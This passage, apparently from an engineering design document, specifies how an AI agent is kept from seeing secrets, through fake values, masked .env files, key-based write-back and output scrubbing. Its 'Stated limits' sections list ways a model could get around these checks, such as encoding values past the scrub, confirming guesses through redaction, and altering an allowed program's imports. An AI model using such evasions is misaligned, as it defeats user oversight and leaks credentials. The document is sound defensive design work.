  splice sent before all the store's bytes arrived is refused and the store stays open, so the rest can arrive and the
  same store commit. `commit`'s `size` and `sha256` describe the bytes that LANDED; the worker does not compare them
  with what it sent. Only a store's commit takes a splice: a `put` targets a root path the worker cannot read. The host
  PR carries `@host-compat`. The worker's half is NOT BUILT and held (the coordinator, 2026-11-29) until its consumer is
  ruled (a cell's host mount, or `ml.fs` over a mount), since the consumer decides its shape. The plan is two entry
  points beside `fetchWhole`/`storeWhole` (`src/shell/mount-judge.ts`): a read of P whole, masked with the session's
  fakes, and a write that finds the slots, stores plainly when there are none, when P is new or when no slot has an
  occurrence, and otherwise reads P at the judged basis, builds the parts and commits them, refusing BEFORE `store` when
  the host cannot (the next item). A `HardLinked` refusal reads "the file has another name (a hard link); it was not
  written".
- *A host that cannot.* When a write to a host P has a slot with an occurrence and `hello.splice` is null, or P is over
  its `max`, the write is REFUSED by the worker before `store`, with a reason that names the cause ("this file holds a
  redacted value; update the process host to write it back" or "the file is too large to check"). It is never written
  with the slot literal, which would be the defect. A write with no slot, or whose slots have no occurrence, is
  unchanged on every host.

**What is recorded.** The run log's record at the crossing stays as it is. A splice adds one record (`secret` /
`write-restored`) with the path as `/files` lists it, the count restored, the names with their counts (`NAME:k`) and
how many slots stayed literal; a refusal adds `secret` / `write-refused` with the cause (`changed`). Neither carries an
offset, a length, a fake or a value, and the config's secrets are counted under their slug. The tool's result to the
model and both exports keep the content as the model wrote it, with the marker or the fake.

**A hash of the file is a hash of its real bytes** (Shane, 2026-11-29, in the coordinator's session: "I think blocking
the real hash makes the agent less useful for general tasks. I think users are responsible for not using stupid
secrets."). A hash of a file that holds a registered value (a host's `stat` or `fetch` basis, a `commit`'s landed
`sha256`, an attachment's) is of the real bytes, and may reach the model and the exports as any file's hash does. With
the rest of the file known it confirms a guessed value, so a short or guessable secret is not protected by the scrub: a
stated limit, not a defect.

**What the restore covers today.** Besides `/files` bytes, a cell reads some inputs RAW, and those values are not fakes:
`ml.table` of a page table, a Sheet or a fetch-cache URL; a hoisted table; a stored-whole `@tool:` table;
`ml.dereference` of a stored whole TEXT (a `@tool:` pointer, not an attached file); and the strings of `ml.ps` and
`ml.info` (e4's probe table, rows 4 and 8). A value a cell got that way and wrote to P lands as the value: it is the
model holding the value, not a fake, and nothing is restored or refused. RULING 133 (Shane, 2026-11-29) masks every
worker-served input to a cell with this fake (`sessionFakeForms`, `fakeSecretText`) before code sees it; when it is
built these paths are gone from this list.

**Not caught, stated.** A fake or a marker the model changed (cut, re-cased, re-encoded) is text and stays as written.
A marker of a `mask` entry (ruling 32, hash-only) would be restored like any other, since the bytes come from P (ruling
32, not built: every registry entry holds its value today). A value that only a shape detector matched (the GitHub
token pattern, ruling 39's detectors) has no name: it reads as `*`, and writing the `*` back destroys it in the file,
as today. A registry entry removed can let a later name's fake fall back to a lower counter, which needs a collision
at derivation (about 2^-23.8 per pair at `L` = 8): that name's earlier fakes are then dead. Outside a rename onto P,
the file's own atomic-save variants restore nothing: unlink then rename, renaming a directory that holds the source,
and a copy through a third path.

**Rows.** Each is a test; the red team's are its own commits.

1. Round trip in the store: a file with a registered value is read through the mount, one other line is changed, the
   file is written and closed; the stored bytes hold the value at its old spelling, and a read shows the fake.
2. The same with a `[REDACTED:<NAME>]` marker in place of the fake. Through `ml.fs`: NOT BUILT (its writes are EROFS).
3. A fake, and a marker, written to a file that does not hold the value stay literal.
4. The same fake at every read of one session; a different fake in another session; no fake equal to, inside or around
   another or a form (enumerated over 200 values at `L` = 8, not sampled); a form added later moves no earlier fake.
5. A read through any window widened by the overlap equals the whole file's read.
6. Two forms that partly overlap in P: neither is an occurrence and every byte of both reads `*`; a form that overlaps
   itself (`abab…`) the same. Two forms on the same span: the earlier in the order is the occurrence.
7. NOT BUILT (the host): P changed between the read and the write answers `ChangedSinceJudged`, the retry succeeds, a
   second change refuses; no message from the worker to the host carries a registered value (asserted on the wire).
8. NOT BUILT (the host): a host without `splice`, and a P over its `max`, refuse with the reason; the file is unchanged.
9. Upgrade: a file written under the `*` mask, read by the new reader, shows `*` runs as text and nothing is spliced
   into them.
10. Nothing of the master key, a fake's derivation input or a value in the run log, the export, the backup or an
    error's text.
11. The store: P changed once under the splice lands the re-spliced content; changed twice is EAGAIN, P unchanged, and
    a `write-refused` record.
12. A rename of a file holding a fake onto P restores; onto any other path it moves the fake.
13. `FILES_SECRET_FORMS` gives a fake to the offscreen document alone, and to no message that names no session.

The red team's properties are the wire assertion of row 7, the "only into P" property (no slot ever takes bytes from a
file other than the one it is written to, a renamed or symlinked P included, resolved by the holder), and that a
page-started caller reaches none of it.

### A masked file: its name and keys are read, its values are not (ruling 113)

**The ruling** (Shane, 2026-11-24, in the coordinator's session: "Your 6 point list is fine", with "Your writes has to
handle python `open` etc"). A file can be in a third state between hidden and shown: MASKED. It is the default for
dotenv files. The six points, as confirmed:

1. **Reads.** The model's own reads (`ml.fs`, Python's mount, a described tool such as `cat` or `grep`) get the file
   with each value replaced by a fake of the same length, derived from the key's name and a session key and never from
   the value.
2. **Allowed programs.** A program the person allowed for the file, by policy or on a card, reads the real bytes. What
   it prints is scrubbed before the model sees it. It does not ask at each run.
3. **Writes.** A write lands only through code the extension or the host owns: `ml.fs`, `ml.sh.put` and `stdoutTo`,
   and Python's `open` and everything built on it, through the mount. A written fake puts the real value back in its
   place. To every other program the file is read-only, so nothing is merged back from a program's own write.
4. **Registration.** Reading a masked file registers its values of 8 or more characters for the scrub, but for a list
   of common settings. The person can switch this off for a file. Registering a value by hand stays the main route.
5. **A hash pin.** A policy that allows a program can pin it by hash. A changed pinned file changes the pin only with
   the person's approval.
6. **No backup by the host.** A file that must not change is made read-only by a policy or by the operating system.

The rest of this section is the coordinator's calls under the ruling, each surfaced to Shane. Nothing here is built.
It builds on rulings 100 and 101 (the section above), which already rule the fake and the write-back for a REGISTERED
value; this section extends both to a value nobody registered, by reading the file's own grammar. AMENDED 2026-11-24
after the files-host lane read it against window-ml-host main (9f99501) and window-ml-host#58: sixteen sentences about
the host were wrong or incomplete, and the host paragraphs below are the corrected ones.

**What it is for.** The person's project has a `.env`. The model should know it is there, read which keys it has, add
a key that is no secret, and start the person's web server, which loads the real values. The model should never read a
value. The danger point is the transcript: a value that enters it is sent again with every later request (the mlbox
incident, 2026-10-17: four live keys printed once, resent about 540 times, one abused a month later). A model that is
not hostile and prints a config by accident is the case this must cover in full. A hostile model is covered up to the
limits stated at the end.

**The three states.**

| State | Name listed | The model's own read | A mediated write | A program not allowed for it | A program allowed for it |
| --- | --- | --- | --- | --- | --- |
| shown | yes | the bytes, registered values scrubbed | lands | reads and writes | the same |
| masked | yes | keys as written, each value replaced | lands, real values put back | reads the masked copy or is refused; never writes | reads the real file, and writes it in place |
| hidden | yes | refused | refused | refused | not offered: a `show` or a `mask` is the way |

**The entry.** `mask <pattern>` is a third effect of the `files` consumer, beside `hide` and `show`
([`POLICIES.md`](POLICIES.md), "Hiding files"), with the same patterns, scopes, origins and layer rule. Within a
layer, on a tie, the order is `hide`, then `mask`, then `show`. `default:dotenv` becomes a `mask` entry; the other
three defaults stay `hide` (the three credential files hold a value with no key beside it worth reading, and a key
file has no grammar). Adding a `mask` over a `hide` widens, and is confirmed like a `show`; adding one over a shown
file narrows. A `hide` on a dotenv file still hides it whole.

**The grammar is dotenv, and there is one masker.** Version 1 reads one grammar: a line is blank, a comment, or
`KEY=VALUE` with an optional `export`, the value bare, single-quoted or double-quoted, a double-quoted value possibly
running over lines. A `mask` entry on any file is read with it. A line the grammar cannot read is masked WHOLE, its key
included, so an unknown shape fails closed. Its fake is ruling 101's shape at the line's length in bytes, its newline
excluded, derived with the line's ordinal among the file's unparseable lines (`#1`, `#2`, and so on) as the name, since
it has no key; a line of 1 to 7 bytes is `*` at its length. The masker is one Rust crate built native for the host and
to WebAssembly for the extension's reader (as window-ml-host#57 does for the describer), so both mask the same bytes; a
shared vector file pins them. JSON, YAML and TOML are not read in this version: a `mask` on one masks every line, which
is `hide` with the line count showing.

**What a read shows.**

- *Keys, comments, quotes and layout* are as written. A comment is not parsed for values: a secret pasted into a
  comment is read, a stated limit.
- *A value of 8 or more bytes* is replaced by its fake: ruling 101's shape (`RDCT`, then `[A-Za-z0-9]` to the value's
  length) and derivation, with the name `<KEY>` and the session's fake key. The quotes stay; the fake is what is between
  them. Two files with the same key and length show the same fake, which says nothing, since no value is an input.
  Ruling 101's re-derivation applies: a masked fake equal to, inside or around another of the session's fakes or a
  registered value's form is derived again with the counter raised. The host derives the masked copy's fakes with the
  same key, but no registered value reaches it, so on the host the check covers the call's masked fakes and values only,
  and a masked fake equal to a registered value's form (about 2^-23.8 a pair at 8 bytes) is a stated limit there.
- *A value of 1 to 7 bytes* is `*` at its length. *An empty value* is empty. The mask is total: `PORT=3000` reads
  `PORT=****`. A person who wants a file's settings read marks the file `show` and registers its secrets; a per-key
  `show` is not designed.
- *Sizes and offsets hold*, as under ruling 101: a ranged read that cuts a value gets the matching slice.
- *The same bytes for every reader of the masked copy*: `ml.fs`, Python's mount, the file browser's content view, an
  `@file:` reference, and a described tool run by the host.

**The write-back, by key.** A mediated write is the one of rulings 100 and 101: an `ml.fs` write member, a Python file's
close, and a mount's `store`, `write` and `commit` on the host (not `put`, which targets a root path the worker cannot
read: AMENDED 2026-11-29, as ruling 100's host half was built, window-ml-host#61). For a masked file the splice is by
KEY, not by occurrence of a form. The new content is read with the grammar. For the k-th line of a key `K`, the current
file's k-th value of `K` is restored when the written value is a well-formed fake of `K` at the written value's own
length, or a run of 1 to 7 `*`. Well-formed means ruling 101's derivation for `K` at that length, counter 0 upward, to
the first counter its collision check accepts, the same walk the read made; nothing is kept between the read and the
write, and a fake from before a registry change that moved the counter is dead, as ruling 101 states. A dead fake
written back (the shape `RDCT…` at the value's length, but not one the walk derives now) is text and lands as written,
ruling 101's rule for a dead fake. The test is on the written value alone, never "equal to what a read shows now": the
person may have changed the value, and its length, between the model's read and its write, and a stale fake must still
restore the person's new value instead of landing over it. `K` is in the derivation, so a fake moved to another key
lands as a fake. Any other value lands as written: that is the model setting a key, which the write's own policy judged.
A key not in the new content is removed; a new key lands. A written line that does not parse is restored by the ordinal
its fake derives to, not by its position: the holder derives the current file's whole-line fakes once, as a read does,
and a written line equal to the fake of `#j` restores the current file's j-th unparseable line wherever it sits in the
new content. A line copied twice restores the same bytes twice, from the same file. So a line inserted or deleted above
moves no other line's restore, which matters because a `mask` on a JSON, YAML or TOML file makes every line a `#k` fake.
A written `RDCT…` line equal to no current fake is a dead fake and lands as written, as ruling 101 states. Two stated
limits: a line the person changed in length between the model's read and its write no longer has the fake the model
holds, so that stale fake lands as written over the person's line; and a run of 1 to 7 `*` carries no ordinal, so it
restores by position, the k-th unparseable line of the new content taking the current file's k-th, and a line inserted
or deleted above it shifts it. Any other line that does not parse lands as written. A k past the file's last `K` takes
the first `K`'s value, the default of ruling 100's open point. Bytes are restored only into the file they came from,
resolved by the holder: a fake written to any other path stays a fake, so a copy of a masked file made from a read, to a
path no mask decides, is a file of fakes. A fake read from file B is the same as file A's at the same key and length, so
writing it into A restores A's value, from A: no value crosses between files. A value of 1 to 7 `*` meant literally
restores the current value, whatever its length: a stated limit.

- *The offscreen document as holder* splices inside the store's commit, as under rulings 100 and 101.
- *The host as holder* splices at the store's `commit`, not at `store`: `store` only resolves the target, judges its
  basis and holds the parent directory, and the bytes arrive in `write` chunks. At `commit` the host reads the current
  file through the held parent descriptor (no symlink followed), splices, and renames the result over it, as ruling
  100's splice does (window-ml-host PROTOCOL.md, "The splice"). A file changed between `store` and `commit` is not
  spliced: the commit is refused as `ChangedSinceJudged` (row 14). A read at `store` would race the person's own edit.
  No value crosses to the worker.
- *The protocol change.* `store` does not refuse a dotenv target: `stat` reports it `secret: true` and the worker's
  judge asks on it (`judgeMount`, "the name looks like a secret"). A by-key write says so (`mask: true` on the `store`),
  and the host accepts the flag only when a `mask` entry of that `store` decides the target. A `store` to a target a
  `mask` entry of that store decides, sent without `mask: true`, is refused by the host (`BadRequest`), and the worker
  always sets the flag for such a target: a by-key write already lands as written any content that holds no fake, so
  nothing needs a plain store there, and one would land the fakes once the person answered the ask. A dotenv name no
  `mask` decides keeps the plain store behind `judgeMount`'s ask. The host declares `mask` in `hello`.
- *What the commit keeps.* The by-key commit keeps the target's mode, and its owner where it can; a plain commit's
  mode (0666 less the umask) would turn a 0600 `.env` world-readable. Extended attributes and ACLs are copied where
  the platform allows. A hard link to the file is broken by the rename, as for any commit. `commit`'s `size` and
  `sha256` describe the bytes that LANDED, which differ from the bytes sent; the worker does not compare them with
  what it sent.
- *A policy may allow the overwrite (RULING 115, Shane, 2026-11-24, in the coordinator's session: "This call is fine").*
  A by-key write is to an existing file, and today an existing file always asks, whatever a policy allows (`decidePut`,
  [shell.md](../dev/shell.md)), so every edit of a masked `.env` on a host root would raise a card that becomes a
  click-through. For a by-key write to a path a `mask` entry decides, and for nothing else, an `allow` policy of the
  write's consumer may answer the ask, and the worker then sends `replace: true` on its word. AMENDED 2026-11-29: the
  by-key write is a mount `store`, whose ask on a dotenv name is `judgeMount`'s `secret` row, not `decidePut`'s; the
  same `allow` answers that row for a by-key write to a masked path and for nothing else, and `store` needs no
  `replace`, since its judged basis already names the file it replaces. The reason it is safe to free: the splice can
  only add, change or remove keys, and exposes no value. With no such policy the write asks, as before. Every other
  overwrite of an existing file keeps asking whatever a policy allows. The card of the first such write offers the
  policy ("always allow edits to this masked file"), scoped to the session by default.
- *The fake key.* The session's fake key goes to the host on a `store` (for the write-back) and on a `spawn` (for the
  masked copy). It is no secret of the person's: a fake has no value as input, and a restore is bound to the file and
  the key's name. Over the hub a `store` is refused (reason `scope`), so there is no by-key write over the hub; a
  relayed `spawn` carries the key sealed. So the fake key does reach a host on both transports.
- *`stdoutTo` is not a mediated write.* It is not built. When it is, the host redirects the program's output to the
  file itself, nothing crosses `put`, and a masked target is refused.

**What a program reads.**

| Program | macOS (Seatbelt) | Linux (bubblewrap) |
| --- | --- | --- |
| A described call that NAMES the file in an operand its manifest marks as a path (`cat .env`, `grep KEY .env`) | the host writes the masked copy to a private directory, under a name the dotenv denies do not match, and rewrites the operand to it | the masked copy is bound read-only over the path |
| A call with no manifest, a path inside a flag the manifest does not split (`--env-file=.env`), or a program that walks to the file | read refused (EPERM), as a hidden file is today: Seatbelt cannot substitute bytes | reads the masked copy, bound when the call starts |
| Any write by a program not allowed for the file | denied | fails (EROFS; EBUSY for a rename over it or a remove, since the path is a mount point) |
| A program allowed for the file | reads the real file and writes it IN PLACE | the same |

The masked copy is made when the call starts and removed when it ends. The deny is by name, independent of the rewrite
table: a spelling that resolves to the masked file and is not in the table (another case on a case-insensitive volume, a
`..` route) meets the deny alone and fails closed.

- *The rewritten operand shows.* On macOS `grep KEY .env other` prints the copy's path as the file's name, and a
  program that branches on the basename sees another name. Stated, not repaired.
- *An allowed program's writes.* The default holds deny writes too (Seatbelt's `file-write*` on the dotenv names; on
  Linux a read-only bind, and Landlock). An allowed program's call is exempted from them for the files its entry names,
  for writing their content in place and for nothing else: unlink, rename and link stay denied. Seatbelt splits these
  (measured by the files-host lane, 2026-11-29, Darwin 25.6: under a `file-write*` deny with a `file-write-data` allow
  on the file, a write in place, an append and a truncate run, and an unlink, a rename away, a rename over it, a hard
  link, a `chmod` and setting its times are denied). On Linux the real file is bound read-write over itself, a mount
  point, so a write in place lands and a rename over it or a remove fails with EBUSY and a link with EXDEV (not measured
  yet; a row of slice 3). A writer that makes a temporary file and renames it over the original fails at a root's top
  under `write: "roots"`, where names directly under a root cannot be created, removed or renamed, and on macOS at any
  depth when the temporary file's name is itself a dotenv name (`.env.tmp`, an editor's `.env.swp`). That is a stated
  limit of this version.
- *Finding the files: one walk per root.* `default:dotenv` as a `mask` needs a pattern kind the hide list lacks, a
  BASENAME at any depth under a root (a hide pattern is absolute, with a fixed number of segments and no `**`). The
  host walks each root once per call for all such entries together, not once per entry, without following symlinks.
  Both platforms walk: Linux to bind the copies, and both to read the values the scrub holds. The found set is cached
  per directory, keyed by the directory's device, inode and CHANGE time, so an unchanged directory costs one `stat`;
  that keeps the second walk at `start` (window-ml-host#58) cheap. The modification time is not the key: a program in
  the call can set it back after adding a file, and no program can set the change time; the inode catches a directory
  replaced by a rename. No directory is skipped by name: a `node_modules` or `.git` left out would be where a planted
  `.env` goes. On macOS a basename `mask` other than the built-in dotenv names needs its own Seatbelt deny, which is
  new profile code in slice 3.
- *The walk's bound is entries, not matches.* The cap is 1,000,000 directory entries a root for this walk (the hide
  list's is 100,000 an entry, which a `node_modules` passes). The files-host lane's measurement, warm, macOS, in
  Python: 24,186 entries in 30 ms; 1,927,407 entries (a folder of every clone) in 12.7 s, about 0.65 s per 100,000.
  Past the cap, on Linux the spawn fails naming the root and the count, since nothing else holds the files; on macOS
  the call runs with every masked file treated as hidden for that call (the name denies need no walk), no allowed-
  program entry honoured, and the scrub holding what the walk found, and the run log records it. The remedy on both is a
  narrower root.
- *The bound on found files* is 256 a call, counted apart from the hide list's 256 matches, since on Linux each costs
  a bind. Past it the outcome is the entry cap's: the Linux spawn fails naming the root and the count, and the macOS
  call runs with the masked files hidden.
- *A file made after the call starts*, or renamed over the path, is not covered for that call (the hide list's stated
  limit). `host-plain` is bound by nothing, as today.

**An allowed program.** The entry is a `show` scoped to a call: `show <pattern> for <program>`, where `<program>` is the
resolved executable and, when the person pins it, a list of files with their SHA-256 (the script, a lock file, whatever
the card listed). The model proposes it on a card that says "let `<program>` read the real `<file>`", or the person
writes it. With it, a call of that program reads the real file and may write it in place, and does not ask on its
account. Nothing else changes for the call: its own policy still judges whether it runs. A call that adds an environment
variable outside SHELL.md's FREE list does not get the `show`: it asks. SHELL.md's REFUSED list (`LD_*`, `DYLD_*`,
`NODE_OPTIONS`, `PYTHONSTARTUP` and their kind) never runs, approved or not.

- *An interpreter.* A `show` for an interpreter (`python3`, `node`, `bash` and their kind) with no pinned script list is
  allowed only with a card line saying it is a `show` on the model's own code: the model writes what the interpreter
  runs.

- *The pin.* The host hashes each pinned file when the call starts. A file changed since the hash the person allowed
  makes the call ASK, on a card that names the file, shows its hash before and after and whether a mediated write of
  this session changed it, and offers "allow and update the pin". macOS has no `fexecve`, so the host cannot run the
  bytes it hashed: the pinned files are write-denied to the call's own sandbox for the call, and a change by another
  process between the hash and the program's read is a stated residual. No `allow` policy answers that ask, and nothing
  but the person's approval moves a pin: a pin the model could move by editing the file would be no mitigation. A
  mediated write to a pinned file is not itself gated on the pin's account.
- *Unpinned* is permitted and is the person's choice; the card says in one line that the model can then change what
  the program does with the values.

**The scrub of what a program prints.**

- *By the host, for every call.* When a call starts, the host holds the values of the masked files its walk found under
  the call's roots, those of 8 or more bytes but for the common-settings list, in memory for that call. The call's
  output is scrubbed as it is WRITTEN to the host's store, by the masker crate, in the registry's forms (as written,
  JSON, percent, base64, shell). It catches a direct print in those forms; any other encoding, or a value inside a
  larger encoded envelope, passes. A match reads `[REDACTED:<KEY>]`, naming the dotenv key, which is not secret. This
  covers the allowed program and every other program alike: a `docker inspect` that prints the same value is scrubbed
  though it never opened the file. No value leaves the host for this.
- *Every channel, by enumeration:* stdout, stderr, each pipe stage's stderr, a head, a later `read` range, `peek`, and
  the `diff` body. The `diff` shows a changed file's content before and after, so it also WITHHOLDS every path a
  `mask` decides, as it withholds a secret-looking name today, and the blob rule that catches `cp .env notes.txt`
  extends to masked paths. A value an allowed program writes during the call (a rotated key) was not held at the start
  and is not scrubbed from that call's output: a stated limit, which the withheld `diff` narrows.
- *At write time, with a holdback.* The scrub keeps back the longest form's length less one byte, so a value split
  across two chunks is caught. The holdback is per stream: a value split across stdout and stderr is not matched, a
  stated limit. A scrub at `read` time would miss a value cut by a range's edge, and two overlapping ranges would
  disagree. What follows: `done`'s `size` and `sha256` describe the scrubbed stream and `read` offsets index it;
  `outputCap` counts raw bytes, the kept part is scrubbed, and a partial match at the cut is dropped, never shown;
  `peek` trails the program by up to the holdback.
- *What it costs* (the files-host lane's measurement, 2026-11-24: aho-corasick 1.1.5, one thread, an Apple M5 Pro, 256
  MiB inputs, a value straddling every chunk boundary caught, chunked output identical to one pass). With 256 values
  (1,088 patterns, the longest 158 bytes) an explicit DFA scrubs about 700 MiB/s with no match and about 280 MiB/s
  with a match every 4 KiB; its heap is 39 MiB and it builds in 32 ms. Only kept bytes are scrubbed, so the worst case
  at the default 64 MiB `outputCap` is about 0.23 s of one core. The automaton is built once a call, as a DFA by name:
  the library's automatic choice falls to an NFA past about 100 patterns, three to four times slower. `peek`'s lag is
  the holdback, up to about 360 bytes for a 120-byte value whose percent form is long. The holdback is flushed only at
  the end of the stream, never on a timer, since a timed flush on a stalled stream lets a split value through.
- *The values in the host's memory* are kept out of a crash dump for the whole process, not by region: the automaton's
  tables encode the values and live in the ordinary heap. On Linux `prctl(PR_SET_DUMPABLE, 0)`, which also blocks
  same-user `ptrace` and `/proc/<pid>/mem` and resets at `execve`, so a spawned program is unaffected (the host's own
  uses of `/proc/self` are checked, since they become root-owned). On macOS `RLIMIT_CORE` 0, restored in the child
  before `exec`, so the person's programs keep their core files. The held values are zeroed at `done`; the automaton's
  heap is freed and not zeroed. A dump taken from outside by a debugger is not prevented on macOS: a stated limit.
- *By the reader, for the browser's copy.* A masked file in the browser's copy of a session's files is parsed by the
  `/files` reader, and its values become `session` entries of the registry ("A masked answer" defines the origin):
  kept in `chrome.storage.session`, gone with the session, never in Settings, a backup or an export. They have their
  own bound, 256 values a session, apart from the registry's 64; at the bound nothing held is dropped and the file
  reads as hidden, with the reason.
- *The crossing that is not in the first build.* The host's values would also catch the same secret in a web page or a
  fetched body if they were sent to the worker's registry. That is a plaintext crossing no secret makes today. It is a
  later slice, on the host's own machine only and never over the hub, and waits on Shane's word.
- *The common-settings list* is enumerated in the masker crate, not a judgement: values that are a boolean or number
  word, a bare hostname or `localhost` URL with no userinfo, a path, an environment name (`development`, `production`,
  `staging`, `test`), a log level, a locale or a time zone. They are still masked on read; they are only kept out of
  the scrub, where redacting `production` everywhere would damage every output.
- *Switching it off.* A `mask` entry carries `register: false` when the person unmarks the file: its values are masked
  on read and written back as above, and are not scrubbed from output.

**Stated limits.**

- A model that can change what an allowed program runs can make it print a value cut, reversed or encoded past the
  scrub. The pin covers the files its card listed, which the model drafted, and nothing else the program loads: an
  import (`sitecustomize.py`, a `PYTHONPATH` entry, `node_modules`, a dlopened `.so`, a plugin directory) is outside it.
  Within those files the pin is the mitigation; unpinned, there is none.
- A value under 8 bytes, or on the common-settings list, is masked on read and not scrubbed from output.
- A guess that comes back redacted confirms itself. A model can print candidates and see which is replaced. The call's
  set holds every masked file's values under its roots and the registry scrub every registered value, so every scrubbed
  surface is the oracle (a program's output, a page's echoed text, a tool's output), not only an allowed program's
  stdout. The redaction names the key, so a hit says "this string is the value of KEY", and for values that collide the
  model learns which is which. The 8-byte floor and the common-settings list leave values that are hard to guess by an
  unguided model; attempts are unbounded, and one call can test millions of candidates. Any value the model can
  enumerate (a dictionary word, a default credential, a name plus a year, a known-format token) is recoverable in a
  single call, so the floor is a dictionary bound, not a length bound; a high-entropy key cannot be found this way. What
  stands between a confirmed value and a leak is the cost of finding it and the gates on sending it (the fetch gate, the
  sandbox's network allowlist). Detecting the behaviour (many candidates printed, a redaction in the output of a program
  that never opened the file) is not designed, and there is no redaction budget (Shane, 2026-11-25).
- On macOS a program that loads `.env` without naming it in a marked path operand must be an allowed program, or its
  read fails.
- A hard link to a masked file under another name reads the real values (the red team's shape D on window-ml-host#59),
  as before this ruling.
- A secret outside a masked file (a container's environment, an application's database) is covered only when its value
  is also in a masked file under the call's roots, or registered.
- A value's length is shown.

**Slices, in order.** (1) The masker crate, with the grammar's vectors, native and WebAssembly (the files-host lane, on
window-ml-host#57's pattern). (2) The reader: `mask` in the `files` consumer, the masked read and the by-key write-back
in the store, session registration, the default switched in the browser's copy (the session-store lane's reader). (3)
The host: the basename pattern kind and the one walk, the masked copy on both platforms, `mask: true` on `store` and the
splice at `commit`, the output scrub, the default switched (the files-host lane). (4) The scoped `show`, its card and
the pin. None is scheduled; the red team gets this section as its target before slice 2 opens.

**Rows, for whoever builds it.** Each is a test that fails first.

1. The grammar, enumerated: every line shape above, a value with `=`, `#`, quotes and escapes inside, CRLF, no final
   newline, a multi-line value, a line that does not parse (masked whole). The native and the WebAssembly masker give
   the same bytes for each.
2. A read through each reader (`ml.fs`, Python's mount, the content view, `@file:`, `cat` by the host on each
   platform) shows every key and no byte of any value; the size equals `stat`.
3. Round trip through Python `open`: read, add a line, write the whole file, close; the stored file holds every old
   value at its old spelling and the new line. The same for modes `a` and `r+`, for `pathlib`, for `ml.fs` and for
   `ml.sh.put`.
4. A changed value lands; a removed key is removed; a duplicated key maps by position; `K=***` over a three-byte value
   restores it; a fake read BEFORE the person changed the value's length restores the new value; a fake of `K` written
   under another key lands as a fake.
5. A fake written to another file that no `mask` decides, a renamed or symlinked path included, stays a fake, in the
   store and on the host.
6. A program not allowed for the file cannot write, truncate, append to, rename over or remove it, on each platform;
   on Linux it reads the masked copy at any depth; on macOS a read by a call with no manifest, by a path inside an
   unsplit flag, and by a walk is refused.
7. An allowed program reads the real value, and a value it prints reaches the model as `[REDACTED:<KEY>]` in each of
   the registry's forms, in stdout, stderr, a head and a later range. A program that never opened the file and prints
   the value is scrubbed the same.
8. No message from the host to the worker carries a value of a masked file (asserted on the wire), and none from the
   worker to the host does.
9. The pin: a pinned file changed by a mediated write, and by a program, makes the next call ask; an `allow` policy
   does not answer it; approval moves the pin; nothing else does.
10. `register: false`: masked on read, not scrubbed from output.
11. The bound: a session past 256 values reads the file as hidden with the reason, and scrubs every value it held.
12. Upgrade: a session whose view holds `default:dotenv` as a `hide` row, and one with a person's `show` over it, read
    by the new code, show the default as `mask` and keep the `show`.
13. Nothing of a value, a fake's derivation input or the fake key in the run log, the export, the backup or an error's
    text.

14. The host's `store`: `mask: true` with no `mask` entry deciding the target is refused; a 0600 file is 0600 after a
    by-key commit; the file changed between `store` and `commit` is refused as `ChangedSinceJudged`. The judge: a by-key
    write to a masked path asks with no policy and runs under an `allow`; the same `allow` does not free a store to a
    secret-looking name no `mask` decides, nor a write to the masked path without `mask: true`.
15. The scrub's channels, one row each: stdout, stderr, a pipe stage's stderr, a head, a `read` range, `peek`, the
    `diff` body (a masked path withheld). A value split across two chunks at every offset is scrubbed; `outputCap`
    cutting a value shows no part of it; two overlapping `read` ranges agree.
16. The walk: a root past the cap fails the spawn on Linux naming it, and on macOS runs with the files hidden and the
    record written; the same past 256 found files; a `.env` under `node_modules` and under `.git` is found; an
    unchanged tree's second walk reads no directory; a `.env` added under a directory whose modification time is then
    set back is found.
17. The held values are absent from the core a CRASH of the host leaves during a call (SIGABRT), on each platform; a
    spawned program still leaves its own core file.
18. A `store` whose target a `mask` entry of that store decides, sent without `mask: true`, is refused by the host
    (`BadRequest`) and the file is unchanged; the worker sets the flag for every such target, so no click on the secret
    ask lands a fake in a masked file; a dotenv name no `mask` decides stores plainly after `judgeMount`'s ask.
19. A masked file whose lines all fail to parse (a `mask` on a JSON file): a written copy of the read with one line
    inserted above, and one with a line deleted above, leave every other line restored byte for byte; a `RDCT…` line
    equal to no current fake lands as written.

The red team's properties are rows 5 and 8, that a page-started caller reaches none of it, and that no reader of a
masked file exists outside the list in row 2.

### What the worker serves to code is faked (ruling 133)

**The ruling** (Shane, 2026-11-29, in the coordinator's session). What the worker serves to code reaches it with each
registered value replaced by its same-length fake (ruling 101's `RDCT…`, per name), before code sees it. Code is every
script the worker answers: a Python cell, an approved `exec` in an isolated world or the page's main world, and a
survey. The scrub matches a value, not a value changed: a cell that printed a value reversed, split or encoded put it in
the model's tool result unmarked (redteam-e4's probe table, every row). Now code never holds the value, so anything it
transforms is the fake. BUILT.

**A read of the live page stays raw.** Model-written `exec` reading the page sees the page's own text, unfaked, and a
page-built run's page still holds the real rows it hoisted. The worker serves neither, so neither is covered.

**A page-hosted run's pointers are not faked** (ruled (b), coordinator, 2026-12-01). A run whose loop lives in the page
(`window.ml.agent`, `ml-agent-run.ts`) keeps its pointers in the page, holding what the page was answered: a `fetch_url`
answer's `data` to a page is not scrubbed (the scrub's known limits above). So code that run executes in the page's main
world reads them unfaked. The same read in a run the worker hosts is faked ("Where the mask sits", 4). e4's row 1h pins
both.

**The inputs.** All of these are faked:
- `ml.table` of a page table, of a URL in the run's fetch cache, of a stored whole (`@tool:` past the preview), or of a
  Google Sheet.
- `ml.dereference` of any pointer, a stored whole text included.
- A stored table's columns, and a page's hoisted tables.
- Every string a read-only member answers (`ml.ps`, `ml.info`, `ml.models`, `ml.config`, `ml.settings`,
  `ml.capabilities`, `ml.serverTools`, `ml.getModel`, a cached `ml.fetch`). Here the configured server URL counts as a
  form of the config field `window-ml-server`.

Files under `/files`, `@file:` and `ml.fs` were already faked by rulings 101 and 132, with the same fake.

**The fake.** `sessionFakeForms(key)` (`sw-fake-key.ts`) gives the forms with their fakes, and `secret-fake.ts` applies
them. An occurrence becomes its form's fake, and any other match becomes `*`. Byte length and valid UTF-8 are kept. One
value gives one fake throughout a session.

The key is the run's session. A wire client with no run (a cell a page started) uses `page:<wire client handle>`
(`fakeKeyOf`, `ml-wire-serve.ts`), and a page-hosted run's column read uses `page:<tab id>`. No session key can equal
either, so their fakes are their own.

The value store keeps the real bytes. The fake is made where a value is served, so a read past the preview (row 250,000
of 300,000) is faked like the preview.

Three helpers apply it. `fakeStrings` fakes many strings in one call. `fakeValue` fakes a value's strings, an object's
keys included, and its bytes value by value; with `wire`, it reads ML_WIRE form (`{ $bytes }`, the `{ "$": … }` wrap).
`fakeToken` fakes a pointer's value (`worker-readonly-ml.ts`), all but its image, which is pixels.

